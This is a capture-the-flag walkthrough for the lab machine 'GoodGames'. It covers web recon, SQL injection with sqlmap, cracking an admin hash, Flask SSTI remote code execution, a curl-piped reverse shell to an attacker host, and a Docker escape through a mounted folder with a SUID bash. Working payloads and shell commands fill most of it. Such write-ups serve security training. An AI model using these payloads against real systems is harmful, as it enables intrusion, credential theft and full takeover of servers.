# GoodGames - Easy

```sh
sudo vim /etc/hosts
# add goodgames.htb

nmap -T4 -p- -A -Pn -v goodgames.htb
# TCP scan

sudo nmap -sU -Pn -v goodgames.htb
# UDP scan
```

* open ports & services:

    * 80/tcp - Werkzeug httpd 2.0.2 (Python 3.9.2)

* checking the webpage leads to a community & store page for 'GoodGames' - most of the website content is filler content

* there are some outgoing links in the navbar - '/blog' for a blog page, and '/coming-soon' for a store page

* the blog page does not contain anything interesting, but the top right part of the page includes an account icon - clicking on it prompts for a login/signup form

* the '/coming-soon' page just includes a timer and an email subscribe option for some notification - but it does not seem interesting

* checking the main page source code also reveals the login and signup links -

    * '/login' - gives 405 error, maybe because this endpoint is only for POST calls and not GET
    * '/signup' - includes the registration form and an option to login with an existing account
    * '/forgot-password' - includes a forgot password form with an email input

* we can test checking each of these endpoints - intercept the requests in Burp Suite to understand the flow:

    * we can try logging in first, using common/weak creds

    * test the login option from the home page, by clicking on the account icon - this leads to a POST call to '/login'

    * if we try to login with any creds, we get the 500 Internal Server Error

    * the login could be not working due to invalid creds or lack of login functionality

    * we can test by signing up for an account at '/signup' - create a test account 'test@email.com:testpass'

    * this works and we get the message "You have successfully registered!"

    * we can now try using the login form option from the same page, and try to login using this test account

    * the login works this time, and we are redirected to the '/profile' endpoint

* the '/profile' page has an additional functionality for changing password - using the '/password-reset' endpoint

* before exploring this option, we can check the forgot password form found earlier

* submitting the form with a test email like 'admin@goodgames.htb' shows a POST request is sent to '/forgot-password' with the email data - then we get a message saying that if the email address is valid, an email would sent out with the forgot password link

* as we don't have much info on the forgot password form, we can test the password reset endpoint next from the profile page

* if we submit a test password to change the password, on submitting the form we get a 500 Internal Server Error and are redirected to the homepage

* so the forgot password and reset password options both do not seem to work

* we can try to check the cookie data using Developer Tools, and try to decode it - but it seems to be encrypted

* we can check for basic web enum as well:

    ```sh
    gobuster dir -u http://goodgames.htb -w /usr/share/wordlists/dirb/common.txt -x txt,php,html,md,js -t 25
    # this gives an error, so we cannot do dir scans
    # 'the server returns a status code that matches the provided options for non existing urls'

    # we can try by excluding the given length of false positives
    gobuster dir -u http://goodgames.htb -w /usr/share/wordlists/dirb/common.txt -x txt,php,html,md,js -t 25 --exclude-length 9265

    ffuf -c -u 'http://goodgames.htb' -H 'Host: FUZZ.goodgames.htb' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -t 25 -fs 85107 -s
    # subdomain scan

    # dir scan with medium wordlist
    gobuster dir -u http://goodgames.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,php,html,md,js -t 25 --exclude-length 9265

    # recursive dir scan
    feroxbuster -u http://goodgames.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,php,html,md,js --extract-links --scan-limit 2 --filter-size 9265 --silent
    # need to filter by size instead of status in this instance
    ```

* the dir scan and subdomain scan do not give any useful info

* we can try fuzzing the endpoints found earlier - specifically the '/forgot-password' endpoint - using payload attacks and injection attacks

* we can try standard fuzzing first - for request structure we can refer the intercepted request from Burp Suite:

    ```sh
    curl -X POST -H 'Content-Type: application/json' -d 'Email=test@email.com' http://goodgames.htb/forgot-password
    # this gives a JSON response
    # '{"success":"If the email you supplied is valid you will an email with further instructions to reset your password"}'

    ffuf -u 'http://goodgames.htb/forgot-password' -X POST -H 'Content-Type: application/json' -d 'Email=FUZZ' -w /usr/share/seclists/Fuzzing/UnixAttacks.fuzzdb.txt -fs 116 -s
    # filter with correct size

    ffuf -u 'http://goodgames.htb/forgot-password' -X POST -H 'Content-Type: application/json' -d 'Email=FUZZ' -w /usr/share/seclists/Fuzzing/command-injection-commix.txt -fs 116 -s
    ```

* fuzzing attacks using ```ffuf``` do not lead to anything, so we can test other injection attacks

* we can test for SQLi using ```sqlmap``` - using a saved copy of the POST request from Burp Suite:

    ```sh
    # for the request to the forgot password endpoint
    # copy to a file in Burp Suite

    sqlmap -r test.req --batch --dump
    # no injection attacks found

    sqlmap -r test.req --batch --dump --level 5 --risk 3
    ```

* ```sqlmap``` does not return any injectable payloads for the '/forgot-password' endpoint

* we can test if there is any SQLi possible in the other endpoints that we can interact with - for login and account registration

* test with the intercepted login request:

    ```sh
    sqlmap -r login.req --batch --dump --level 5 --risk 3
    ```

* ```sqlmap``` works for the login form, and it is able to find an injection attack for the 'email' parameter

* the attack dump gives us the MD5 hash '2b22337f218b2d82dfc3b6f77e7cb8ec' for user 'admin@goodgames.htb'

* we can crack the MD5 hash in CrackStation, and it gives us cleartext 'superadministrator'

* now, we can login using these creds, which leads us to the same '/profile' page - but there are no additional features

* if we check the home page for any additional features, a setting icon shows up on the top right - clicking on it leads to a page not found error for the domain 'internal-administration.goodgames.htb'

* we can update this new subdomain entry in ```/etc/hosts```

* trying to access this new page leads to a login page for 'Flask Volt' - an open-source Flask dashboard page by 'AppSeed'

* we can try to reuse the creds 'admin:superadministrator' for this login page - this works

* we are redirected to '/index', the dashboard page for Flask Volt

* we can check all the available pages - we do not have much functionality from the usual options, but we have a Settings page at '/settings'

* the Settings page allows the admin user to update their name, birthdate and phone number

* if we update this info, we can see that the full name field is updated and shown on the same page for admin user

* intercepting this request in Burp Suite shows that this is a POST request sent to '/settings', with the 'name' parameter being the only parameter sent in data

* as the name field is the only one getting updated, we can test for any possible injection attacks in this request as well - intercept the POST call and save it to a file from Burp Suite:

    ```sh
    sqlmap -r name.req --batch --dump --level 5 --risk 3
    ```

* SQL injection attempts using ```sqlmap``` do not work, so we can test for other injection attacks like command injections

* we can test by fuzzing using ```ffuf``` - refer the intercepted request for the format:

    ```sh
    ffuf -u 'http://internal-administration.goodgames.htb/settings' -X POST -H 'Content-Type: application/x-www-form-urlencoded' --cookie 'session=.eJwljkuOAzEIRO_idRZg4wZymRY2oESREqk7WY3m7uNolvVR1fspex5x3sr1fXziUva7l2shHL4xuSWIGYGpV0dCwS06ep2aRI0tlS14I29QZ40ObQwEq1rRTYKwiTTeslOj1Q3NTHBVBZk4E0f21nit-jfpFXUVZYyyQD5nHP80uOQ8j9zfr0c8l9G5Nohpqj7691aws-fiIUiwMUWYpXr5_QOpCT7U.avlc2Q.mIDOmLN1cPS5Bpsz-n1a2JVREOs' -d 'name=FUZZ' -w /usr/share/seclists/Fuzzing/command-injection-commix.txt -fl 491,492
    # this gives a lot of false positives

    # test with other wordlists

    ffuf -u 'http://internal-administration.goodgames.htb/settings' -X POST -H 'Content-Type: application/x-www-form-urlencoded' --cookie 'session=.eJwljkuOAzEIRO_idRZg4wZymRY2oESREqk7WY3m7uNolvVR1fspex5x3sr1fXziUva7l2shHL4xuSWIGYGpV0dCwS06ep2aRI0tlS14I29QZ40ObQwEq1rRTYKwiTTeslOj1Q3NTHBVBZk4E0f21nit-jfpFXUVZYyyQD5nHP80uOQ8j9zfr0c8l9G5Nohpqj7691aws-fiIUiwMUWYpXr5_QOpCT7U.avlc2Q.mIDOmLN1cPS5Bpsz-n1a2JVREOs' -d 'name=FUZZ' -w /usr/share/seclists/Fuzzing/fuzz-Bo0oM.txt -fl 491,492
    ```

* Googling for injection attacks specific to Flask webapps shows that template injections are also possible - we can test using those wordlists:

    ```sh
    ffuf -u 'http://internal-administration.goodgames.htb/settings' -X POST -H 'Content-Type: application/x-www-form-urlencoded' --cookie 'session=.eJwljkuOAzEIRO_idRZg4wZymRY2oESREqk7WY3m7uNolvVR1fspex5x3sr1fXziUva7l2shHL4xuSWIGYGpV0dCwS06ep2aRI0tlS14I29QZ40ObQwEq1rRTYKwiTTeslOj1Q3NTHBVBZk4E0f21nit-jfpFXUVZYyyQD5nHP80uOQ8j9zfr0c8l9G5Nohpqj7691aws-fiIUiwMUWYpXr5_QOpCT7U.avlc2Q.mIDOmLN1cPS5Bpsz-n1a2JVREOs' -d 'name=FUZZ' -w /usr/share/seclists/Fuzzing/template-engines-special-vars.txt -fl 491,492

    ffuf -u 'http://internal-administration.goodgames.htb/settings' -X POST -H 'Content-Type: application/x-www-form-urlencoded' --cookie 'session=.eJwljkuOAzEIRO_idRZg4wZymRY2oESREqk7WY3m7uNolvVR1fspex5x3sr1fXziUva7l2shHL4xuSWIGYGpV0dCwS06ep2aRI0tlS14I29QZ40ObQwEq1rRTYKwiTTeslOj1Q3NTHBVBZk4E0f21nit-jfpFXUVZYyyQD5nHP80uOQ8j9zfr0c8l9G5Nohpqj7691aws-fiIUiwMUWYpXr5_QOpCT7U.avlc2Q.mIDOmLN1cPS5Bpsz-n1a2JVREOs' -d 'name=FUZZ' -w /usr/share/seclists/Fuzzing/template-engines-expression.txt -fl 491,492
    ```

* from the SSTI wordlist, we get 500 Internal Server error for two payloads - ```{{=42*42}}``` & ```{{{42*42}}}```

* if we test manually with similar SSTI payloads such as ```{{42*42}}```, the name field is updated to reflect the value 1764

* this means the webapp is vulnerable to SSTI

* we can test [the multiple RCE payloads given for SSTI](https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html):

    * ```{{os.system('whoami')}}```
    * ```{{os.system('ping -c 3 10.10.14.49')}}```
    * ```{{ cycler.__init__.__globals__.os.popen('id').read() }}``` - this works

* the payload ```{{ cycler.__init__.__globals__.os.popen('id').read() }}``` works, and the name field reflects that it is running as 'root'

* we can test with the ping command using ```{{ cycler.__init__.__globals__.os.popen('ping -c 3 10.10.14.49').read() }}```, and if we setup a ```tcpdump``` ICMP listener on our machine, we get the pings

* so we can convert this to a reverse shell - but we need to first check if we have ```nc``` installed using ```{{ cycler.__init__.__globals__.os.popen('which nc').read() }}``` - but this does not work, which mean ```nc``` is not installed on the target env

* other reverse shell payloads do not work, so we can use ```curl```, which is available on target, to fetch a script and execute it on target:

    ```sh
    echo 'sh -i >& /dev/tcp/10.10.14.49/6666 0>&1' > revshell.sh

    python3 -m http.server
    # host the files

    nc -nvlp 6666
    # setup listener
    ```

* now, if we submit the payload ```{{ cycler.__init__.__globals__.os.popen('curl http://10.10.14.49:8000/revshell.sh|bash').read() }}``` in the name field, we get a reverse shell on our listener

* in reverse shell:

    ```sh
    id
    # root

    pwd
    # '/backend'

    hostname
    # random hostname

    # stabilise shell
    python3 -c 'import pty;pty.spawn("/bin/bash")'
    export TERM=xterm
    # Ctrl+Z
    stty raw -echo; fg
    # Enter twice

    ls -la
    # check the files

    cat Dockerfile

    ls -la project

    cat project/.env

    cat project/run.py

    ls -la project/apps
    # check the other files
    # no useful info

    ls -la /
    # includes '.dockerenv'

    ls -la /home
    # we have one user

    ls -la /home/augustus

    cat /home/augustus/user.txt
    # user flag

    ls -la /root
    # no root flag
    ```

* the enumeration gives us the following findings:

    * the box has a random hostname, possibe Docker container
    * for the webapp, the PostgreSQL DB creds are 'appseed:pass' with secret key 'S3cr3t_K#Key'
    * the root directory contains '.dockerenv' file, which means this is a Docker container
    * we have one user 'augustus' on the box

* as this is a Docker container, we can attempt further enumeration:

    ```sh
    cat /proc/1/status | grep -i "seccomp"
    # this shows the value 2 - which means it is a non-privileged container

    ls /dev
    # shows fewer listings, so this is not a privileged container

    env

    ifconfig
    # the container has IP 172.19.0.2
    # so main host machine would be 172.19.0.1 likely

    ping -c 3 172.19.0.1
    # the ping works, which means the IP is up

    cat /etc/hosts

    cat /etc/resolv.conf

    which nmap
    # nmap is not available
    # we can fetch nmap binary from attacker, and scan for actual host

    wget http://10.10.14.49:8000/nmap

    chmod +x nmap

    ./nmap 172.19.0.1
    # this shows ports 22 and 80 are open
    ```

* the ```nmap``` scan from the Docker container to the actual host box at 172.19.0.1 shows that the ports 22/tcp & 80/tcp are open

* we can try SSHing as 'augustus' using password re-use - we can attempt all creds found so far:

    ```sh
    ssh augustus@172.19.0.1
    # the password 'superadministrator' works

    ls -la

    pwd
    # '/home/augustus'

    ls -la /home
    # no other users

    sudo -l
    # not working
    ```

* at this stage, as we have access for 2 shells - one as a non-privileged user in the host, and another as a privileged (root) user in the container, we can attempt [the privesc method using 2 shells and host mount](https://blog.1nf1n1ty.team/hacktricks/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation#privilege-escalation-with-2-shells-and-host-mount)

* we can get one more reverse shell as 'root' on the Docker container using the same SSTI exploit, on a different listener

* then, once we have two separate shells - one as 'root' on the container, and another with 'augustus' on the host, we can test if this works

* we need a mounted folder for this to work, so we can check for it:

    ```sh
    # in container

    mount
    # this shows '/home/augustus' is mounted
    ```

* as we have confirmed the folder is mounted from host to container, and we have read access to this mounted folder from the actual host, we can abuse this:

    ```sh
    # in host
    cd

    cp /bin/bash .
    ```

    ```sh
    # in container

    chown root:root bash

    chmod 4777 bash
    ```

    ```sh
    # in host

    ls -la
    # the 'bash' binary has SUID set now

    ./bash -p
    # this gives us root shell

    cat /root/root.txt
    # root flag
    ```
